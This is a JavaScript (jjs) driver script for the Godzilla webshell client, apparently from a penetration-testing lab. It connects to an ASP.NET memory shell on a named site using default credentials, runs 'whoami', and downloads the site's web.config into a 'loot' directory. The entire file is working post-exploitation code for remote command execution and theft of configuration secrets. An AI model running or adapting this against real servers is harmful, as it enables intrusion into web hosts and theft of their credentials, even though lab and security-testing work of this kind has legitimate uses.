// NemesIIs lab Godzilla client driver.
// Uses the official BeichenDream Godzilla 4.0.1 client jar (core.shell.ShellEntity,
// CShapDynamicPayload, CSHAP_AES_BASE64) via jjs under Xvfb; no GUI clicking.
// Target: http://elhawamdeya.com/Default.aspx (resolved in Kali /etc/hosts to WEB01).
// Password/key are the public memory-shell defaults: password "pass",
// client secretKey "key" -> derived AES key md5("key").substring(0,16)
// = 3c6e0b8a9c15224a, matching VirtualPathProviderMemoryShell.cs.
var out = [];
var prefix = String(java.lang.System.getenv('GODZILLA_PREFIX') || '/home/kali/lab/loot/godzilla');
function p(s) { print(s); out.push(String(s)); }
function now() { return new Date().toISOString(); }
try {
  var AC = Java.type('core.ApplicationContext');
  AC.init(); AC.setOpenCache(false);
  var SE = Java.type('core.shell.ShellEntity');
  var e = new SE(false);
  e.setUrl('http://elhawamdeya.com/Default.aspx');
  e.setPassword('pass');
  e.setSecretKey('key');
  e.setPayload('CShapDynamicPayload');
  e.setCryption('CSHAP_AES_BASE64');
  e.setEncoding('UTF-8');
  var hm = new java.util.HashMap();
  hm.put('Content-Type', 'application/x-www-form-urlencoded');
  e.setHeaders(hm);
  e.setReqLeft(''); e.setReqRight('');
  e.setConnTimeout(15000); e.setReadTimeout(20000); e.setUseCache(false);
  p(now() + ' url=' + e.getUrl());
  var init = e.initShellOpertion();
  p(now() + ' init=' + init);
  if (init) {
    var payload = e.getPayloadModule();
    p(now() + ' isAlive=' + payload.isAlive());
    var who = payload.execCommand('whoami');
    p(now() + ' whoami=' + String(who).trim());
    var fw = new java.io.FileWriter(prefix + '-whoami.txt');
    fw.write(String(who)); fw.close();
    var b = payload.downloadFile('C:\\inetpub\\elhawamdeya\\web.config');
    p(now() + ' webconfig_bytes=' + (b == null ? -1 : b.length));
    if (b != null) {
      var fos = new java.io.FileOutputStream(prefix + '-web.config');
      fos.write(b); fos.close();
    }
  }
} catch (err) {
  p(now() + ' ERR ' + err);
  if (err.javaException) err.javaException.printStackTrace();
}
p(now() + ' done');
var w = new java.io.FileWriter(prefix + '-result.txt');
w.write(out.join('\n')); w.close();
